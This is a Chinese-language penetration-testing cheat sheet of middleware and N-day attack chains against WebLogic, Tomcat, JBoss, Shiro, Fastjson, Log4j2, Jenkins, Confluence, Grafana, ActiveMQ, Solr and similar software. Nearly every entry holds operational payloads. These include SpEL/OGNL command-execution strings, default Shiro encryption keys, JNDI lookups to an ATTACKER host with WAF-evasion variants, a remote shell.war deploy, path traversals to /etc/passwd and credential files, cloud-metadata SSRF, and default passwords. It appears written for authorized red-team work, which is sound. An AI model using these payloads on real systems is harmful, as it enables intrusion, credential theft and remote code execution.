# 攻击链 02 · 中间件与 Nday（按漏洞类型组织）

> **本表按「漏洞类型 · 组件」组织，不按产品线。** 商业业务系统（办公 OA / 报表 / 边界设备等）的私有路径不收录 —— 那类漏洞修一次就废，复用无价值。
> 收录标准：中间件的协议级缺陷（反序列化 / 表达式注入 / 未授权管理面），这类端点不随某个甲方升级而消失。
> 本篇是"识别特征 → 触发点 → 判据"速查，**不是漏洞百科**：版本/CVE 以现场指纹为准，打之前先 `curl` 确认路径在。
> 通用假点（各条共用）：只要版本号无 PoC；路径 404；WAF 拦但底层已补；回 401/403/业务拒绝码 = 认证在位（不等于系统安全，但这条链没通）。
> 清理：所有"部署 WAR/建 route/建任务/写文件"类，打完必须删（见 `evidence-gates.md` 与 CL 红线）。

---

## 链 41 · 反序列化/T3 · WebLogic

**信号**：`:7001`、`/console/`、`/wls-wsat/`、Server 含 WebLogic。
**打**：XMLDecoder（CVE-2017-10271）`POST /wls-wsat/CoordinatorPortType`（soapenv + `java.beans.XMLDecoder` + ProcessBuilder）→ T3/IIOP（2883/14645，需工具）→ `/_async/AsyncResponseService` → `/console/console.portal` 弱口令 `weblogic/welcome1`。
**算成**：命令回显 / 控制台进后台部署 WAR。
**假点**：wls-wsat 404（已补）；T3 反序列化需匹配 JDK/classpath；控制台口令已改。

---

## 链 42 · AJP文件包含/Manager · Tomcat

**信号**：`:8009`、`:8080`、`/manager/html`、Server 含 Coyote/Tomcat。
**打**：AJP Ghostcat 读 `WEB-INF/web.xml`（需 ajpfuzzer/ghostcat 脚本）→ `/manager/html` `tomcat:tomcat`、`admin:admin` → `PUT /shell.jsp/`（readOnly=false 时）。
**算成**：读到含 DB 密码的配置 / 进 Manager 部署 WAR / PUT 后 GET 能执行。
**假点**：8009 关闭；Manager 强口令；`PUT` 后 `GET` 404（文件未建，常见于 readOnly=true）。

---

## 链 43 · 反序列化/JMX部署 · JBoss

**信号**：`/invoker/`、`/jmx-console/`、`/web-console/`、Server 含 JBoss。
**打**：`POST /invoker/readonly`（序列化 payload）→ JMX Console `HtmlAdaptor?...MainDeployer&methodName=deploy&arg=http://ATTACKER/shell.war` → `/web-console/`。
**算成**：命令回显 / 部署 WAR 后访问。
**假点**：invoker 删除；JMX 要认证；部署被策略拒。

---

## 链 44 · SOAP反序列化 · WebSphere

**信号**：`:9043`/`:8880`、`/ibm/console/`、Server 含 WebSphere。
**打**：CVE-2015-7450（8880 SOAP 反序列化）→ `/ibm/console/logon.jsp` `wasadmin/wasadmin`。
**算成**：命令回显 / 进控制台部署应用。
**假点**：补丁在；口令已改。

---

## 链 45 · 路径穿越 · WildFly/Undertow

**信号**：Server 含 WildFly/Undertow、`/undertow/`。
**打**：`/..%2fWEB-INF/web.xml`、`/%2e%2e/WEB-INF/classes/application.properties` → `:9990/management/` `admin:admin`。
**算成**：读到配置/密钥 / 进管理台。
**假点**：规范化拦住；管理口不可达。

---

## 链 46 · SpEL注入 · Spring Cloud Gateway

**信号**：`/actuator/gateway/`、`/functions/`、Spring Cloud 指纹。
**打**：
1. `POST /actuator/gateway/routes/poc` → `{"id":"poc","filters":[{"name":"AddResponseHeader","args":{"name":"Result","value":"#{T(java.lang.Runtime).getRuntime().exec(\"id\")}"}}],"uri":"http://example.com"}`；
2. `POST /actuator/gateway/refresh`；
3. `GET /actuator/gateway/routes/poc` 看响应头 Result；
4. **`DELETE /actuator/gateway/routes/poc` 清理**；
5. 22963：`POST /functionRouter` + 头 `spring.cloud.function.routing-expression: T(...)`。
**算成**：响应头/回显出现命令输出。
**假点**：只建 route 没 refresh；exec 被 SecurityManager 拦；route 建了但没触发。

---

## 链 47 · 未授权管理面 · Spring Boot Admin

**信号**：`/applications`、`/instances/`、标题含 Spring Boot Admin。
**打**：`/applications` 列应用 → `/instances/0/env` grep 密码 → `/instances/0/actuator/heapdump` → `/sse/notifications`。
**算成**：出被监控微服务的环境变量（含 DB 密码）/ heapdump 提凭据。
**假点**：只列出应用名；env 打码且 heapdump 404。

---

## 链 48 · 反序列化 · Dubbo

**信号**：`:20880`/`:21881`、Dubbo 指纹。
**打**：Telnet 未授权：`echo "invoke com.x.Service.method('poc')" | nc HOST 20880`（先 `ls` 看服务）→ CVE-2020-1948 反序列化。
**算成**：调用到服务方法并回包 / 反序列化命令回显。
**假点**：端口不通；telnet 关闭；反序列化无 gadget。

---

## 链 49 · OAuth2配置缺陷 · Spring Security

**信号**：`/oauth/authorize`、`/oauth/token`、`/login/oauth`。
**打**：CVE-2018-1260 SpEL（authorize + `redirect_uri` 带 `${T(...)}`）→ redirect_uri 绕过（`evil.com#@target.com`、`target.com.evil.com`）→ client_credentials 弱认证换 token。
**算成**：code/token 落到自有域并能换/用；或命令回显。
**假点**：精确匹配白名单；PKCE/state 强制；client 认证强。

---

## 链 50 · RememberMe反序列化 · Shiro

**信号**：响应 `Set-Cookie: rememberMe=deleteMe`、`/shiro/`。
**打**：默认 key 字典（前五：`kPH+bIxk5D2deZiIxcaaaA==`、`2AvVhdsgUs0FSA3SDFAdag==`、`3AvVhmFUsBEF2bEckfh0Vw==`、`4AvVhmFLUs0KTA3Kprsdag==`、`Z3VucwAAAAAAAAAAAAAAAA==`）加密 `CommonsBeanutils1` payload → `rememberMe=` → DNS 回连；鉴权绕过 `..;/`、`/xxx/..;/admin`。
**算成**：dnslog 命中 → 换命令回显；或绕过访问到 admin。
**假点**：只回 `deleteMe`（key 不对）；无 gadget；`rememberMeManager` 未配（有 Shiro 但没开 rememberMe，反序列化不成立）。

---

## 链 51 · 反序列化 · Fastjson

**信号**：JSON 接口、报错含 `com.alibaba.fastjson`、`@type` 被接受。
**打**（按版本路由）：≤1.2.24 `JdbcRowSetImpl` + `ldap://`；1.2.25-41 `L` 前缀；1.2.42 `LL`；1.2.43-47 **缓存绕过**（`a:{@type:java.lang.Class,val:JdbcRowSetImpl}` + `b:{@type:JdbcRowSetImpl,...}`）；1.2.68+ 期望类（`AutoCloseable`/`Exception`）。
**算成**：LDAP/RMI 回连 + 加载类；或本地 gadget 执行。
**假点**：`safeMode` 全开（@type 报错但 DNS 无回连）；需 `SupportNonPublicField` 的链而配置为 false；类不在 classpath。

---

## 链 52 · JNDI注入 · Log4j2

**信号**：任何被日志记录的输入（UA/参数/头/登录名）+ Java 指纹。
**打**（阶梯）：`${jndi:dns://ATTACKER}` 探测 → `${jndi:ldap://ATTACKER/Exploit}` → WAF 变体 `${${lower:j}ndi:`、`${${::-j}${::-n}${::-d}${::-i}:`、`${jndi:${lower:l}dap://}`；注入点逐个试（UA/XFF/Referer/登录名/JSON 字段）。
**算成**：DNS 收到带 `${env:HOSTNAME}` 解析的子域 → LDAP 回连 → 命令执行。
**假点**：只 500 无回连；版本 ≥2.17.1；JNDI 关闭。

---

## 链 53 · 未授权脚本/凭据 · Jenkins

**信号**：`/jenkins/`、`:8080`、`X-Jenkins` 头。
**打**：`/api/json`、`/people/api/json`（未授权列 Job/用户）→ CVE-2024-23897（`jenkins-cli help @/etc/passwd`、`@/var/lib/jenkins/secrets/master.key`）→ `/scriptText` 未授权 Groovy → `/credentials/store/system/domain/_/api/json`。
**算成**：读文件 / 脚本控制台执行 / 出 CI 凭据。
**假点**：只读到 Job 名（信息级）；script 要登录；CLI 需要 admin。

---

## 链 54 · 任意文件读/SSRF · GitLab

**信号**：`/gitlab/`、标题 GitLab、`/api/v4/`。
**打**：CVE-2021-22205（上传带 DjVu metadata 的图片，无需认证）→ `/api/v4/projects?per_page=100`、`/api/v4/users`、`/api/graphql` 泄露 → CVE-2021-22201 项目导入 SSRF（`import_url` 指元数据）。
**算成**：命令执行 / SSRF 拿 AK / 泄露所有项目与用户。
**假点**：版本已修；项目全私有；GraphQL 字段级鉴权在位。

---

## 链 55 · 未授权API/镜像 · Harbor

**信号**：`/harbor/`、标题 Harbor、`:5000`。
**打**：`/api/v2.0/projects?per_page=100`、`/api/v2.0/users` → `/v2/_catalog` → `docker pull TARGET/project/image:tag` → CVE-2019-19026 提权。
**算成**：拉到含代码/密钥的镜像；或未授权用户/项目列表。
**假点**：catalog 403；全私有项目；默认口令已改。

---

## 链 56 · 未授权API · ArgoCD

**信号**：`/argocd/`、标题 Argo CD。
**打**：`/api/v1/applications`、`/api/v1/clusters`、`/api/v1/repositories`（未授权）→ CVE-2022-24348（repo 注入偷 Cluster Secret）。
**算成**：出 K8s 集群凭据/仓库 token。
**假点**：全 401；只出公开 app 名。

---

## 链 57 · 未授权 · Drone CI

**信号**：`/drone/`、标题 Drone。
**打**：`/api/user/feed`、`/api/repos` → 触发构建 `POST /api/repos/{owner}/{repo}/builds?branch=master` → 读日志 `/logs/{build}/{stage}`（含环境变量/secret）。
**算成**：日志里出现 CI secret / 未授权触发构建。
**假点**：只 401；日志脱敏。

---

## 链 58 · 未授权仓库 · Nexus

**信号**：`/nexus/`、`:8081`。
**打**：`/service/rest/v1/repositories`、`/service/rest/v1/components?repository=maven-central` → CVE-2020-3650 路径穿越 `..%2f..%2f..%2fetc%2fpasswd` → `admin:admin123`。
**算成**：读系统文件 / 出仓库制品（含依赖包内密钥）/ 进后台。
**假点**：匿名全关；默认口令改。

---

## 链 59 · 未授权项目泄露 · SonarQube

**信号**：`/sonar/`、`:9000`。
**打**：`/api/components/search?ps=100`、`/api/issues/search?componentKeys=X&ps=100`（issue 含源码片段，grep `password|secret`）→ `admin:admin`。
**算成**：源码片段里出现活凭据 / 进后台。
**假点**：只出项目名；issue 片段已脱敏。

---

## 链 81 · SSTI/未授权API · Confluence

**信号**：`/confluence/`、`:8090`。
**打**：CVE-2022-26134 OGNL（路径 `/${@java.lang.Runtime@getRuntime().exec('id')}/`，URL 编码版）→ CVE-2021-26084（`/pages/doenterpagevariables.action` form 注入）→ `/rest/api/user/search?username=.` 用户枚举 → `/dosearchsite.action?queryString=password` 空间搜索。
**算成**：命令回显 / 全员邮箱与内部文档。
**假点**：OGNL 补丁；只公开空间。

---

## 链 82 · 未授权用户枚举 · Jira

**信号**：`/jira/`、`:8080`。
**打**：CVE-2019-11581 SSTI（`/secure/ContactAdministrators!default.jspa`，需登录+功能开启）→ `/rest/api/2/user/search?username=.&maxResults=1000`、`/rest/api/2/project` → `/rest/gadgets/1.0/g/feed`。
**算成**：SSTI 执行 / 全员邮箱与项目清单。
**假点**：ContactAdministrators 关；只公开项目。

---

## 链 84 · 任意文件读/SSRF · Grafana

**信号**：`:3000`、标题 Grafana。
**打**：CVE-2021-43798 任意文件读（`/public/plugins/alertlist/../../../../../../etc/passwd`，`--path-as-is`）→ 读 `/var/lib/grafana/grafana.db`（含数据源密码）→ CVE-2020-13379 SSRF（`/avatar/1?src=http://169.254.169.254/`）→ `admin:admin`。
**算成**：读到 grafana.db 里的数据源密码 / SSRF 拿元数据。
**假点**：插件路径已修；db 读不到；只 dashboard 未授权（信息级）。

---

## 链 85 · 未授权/原型污染 · Kibana

**信号**：`:5601`、标题 Kibana。
**打**：`/app/kibana` 未授权浏览 → `/api/console/proxy?uri=/_search&method=GET` 导数据 → CVE-2019-7609 Timelion 原型链 RCE。
**算成**：导出 ES 数据 / 命令执行。
**假点**：只登录页；proxy 要认证；版本已修。

---

## 链 91 · 未授权/默认口令 · 堡垒机

**信号**：`/fort/`、`/jumpserver/`、标题"堡垒机/JumpServer"。
**打**：`admin/admin`、`admin/admin123` → `/api/v1/users/users/`、`/api/v1/assets/assets/`（历史未授权）→ 会话回放。
**算成**：进堡垒机 = 拿全部内网主机凭据。
**假点**：口令改；API 已鉴权；只登录页。

---

## 链 93 / 100 · 默认口令+执行器RCE · XXL-JOB

**信号**：`/xxl-job-admin/`、`:9999` 执行器、标题 XXL-JOB。
**打**：`admin/123456` 登录 → 新建 GLUE_SHELL 任务（`jobinfo/add`，`glueSource=id`）→ `jobinfo/start?id=<jobId>` → 执行器侧 `POST :9999/run` 带 `XXL-JOB-ACCESS-TOKEN: xxl-job`。
**算成**：执行器节点命令执行。
**假点**：默认 token 改；执行器不在线；只登录后台没触发。

---

## 链 94 · 反序列化/配置缺陷 · CAS

**信号**：`/cas/`、标题 CAS/Apereo。
**打**：CVE-2022-32548 任意文件读（`/cas/..%2f..%2f..%2fetc%2fpasswd`、读 `application.properties` 拿密钥）→ 伪造 `ST-` ticket。
**算成**：读配置/密钥 → 伪造 ticket 绕认证。
**假点**：路径规范化；ticket 校验强。

---

## 链 96 · 注入/上传 · 禅道

**信号**：`/zentao/`、标题"禅道"。
**打**：`admin/admin`、`admin/123456` → CVE-2022-24968（`/zentao/repo-edit-1-0.html` 命令注入）→ `/zentao/file-upload.html`。
**算成**：进后台 / 命令执行 / 上传执行。
**假点**：口令改；repo 功能关。

---

## 链 97 / 103 · 未授权 · API文档工具

**信号**：`/showdoc/`、`/apipost/`、`/metersphere/`。
**打**：ShowDoc `/server/index.php?s=/api/item/list`、`/api/page/uploadImage` 上传；MeterSphere `admin/metersphere` 登录 + `/api/test/case/list`；Apipost `/apipost/api/project/list`。
**算成**：API 文档（含内部地址/参数/密钥）/ 上传执行 / 默认口令进后台。
**假点**：只公开文档；上传不可执行；口令改。

---

## 链 98 / 99 · 未授权监控 · 若依/Druid

**信号**：`/druid/index.html`、`/prod-api/`。
**打**：`/druid/index.html`（`admin/admin` 或无密码）→ `/druid/sql.json`（SQL 历史含密码参数）→ `/druid/websession.json`（活跃 session 伪造登录）→ 若依定时任务 RCE（`monitor/job`，`invokeTarget` 调 `ReflectUtils.invokeFn`）→ v4.7.5 `system/role/list` 的 `params[dataScope]` 报错注入。
**算成**：Session 劫持进后台 / 定时任务命令执行 / 注入出数据。
**假点**：druid 登录页要密码；sql.json 403；job 建了但 `cron` 没触发。

---

## 链 101 · 未授权 · Eolink

**信号**：`/eolink/`、标题 Eolink。
**打**：`/eolink/db/api/project/list`、`/eolink/db/api/api/list?projectID=1`。
**算成**：出全部 API 文档（参数/测试环境/密钥）。
**假点**：要登录；只公开项目。

---

## 链 102 · 未授权 · YApi

**信号**：`/yapi/`、标题 YApi。
**打**：`POST /api/user/reg` 注册 → `/api/project/add` → `/api/interface/add` 写 `mock_script`（`require("child_process").execSync("id")`）→ 访问 `/mock/1/poc`。
**算成**：命令执行 / 全部 API 文档。
**假点**：注册关闭；mock 功能关；只公开项目。

---

## 链 105 · 未授权/反序列化 · ActiveMQ

**信号**：`:8161`/`:61616`、`/admin/`、标题 ActiveMQ。
**打**：`admin/admin` → `PUT /fileserver/shell.jsp` + `MOVE` 到 webapps → CVE-2023-46604 OpenWire（61616，`ExceptionResponse` 带 ClassPath 指恶意 XML）。
**算成**：上传执行 / 反序列化命令执行。
**假点**：fileserver 只读；61616 不通；补丁。

---

## 链 106 · 未授权配置 · Solr

**信号**：`:8983`、`/solr/`。
**打**：`/solr/admin/cores?indexInfo=false`（列 core）→ CVE-2019-17558 Velocity（`/solr/{core}/select?q=1&&wt=velocity&v.template=custom&...`，必要时先 `POST /solr/{core}/config` 开 `params.resource.loader.enabled`）→ log4j 注入（`/solr/admin/cores` 的 `X:` 头）。
**算成**：命令回显 / log4j 回连 / 索引数据（含 PII）。
**假点**：velocity 关闭；只列 core；log4j 版本已升。
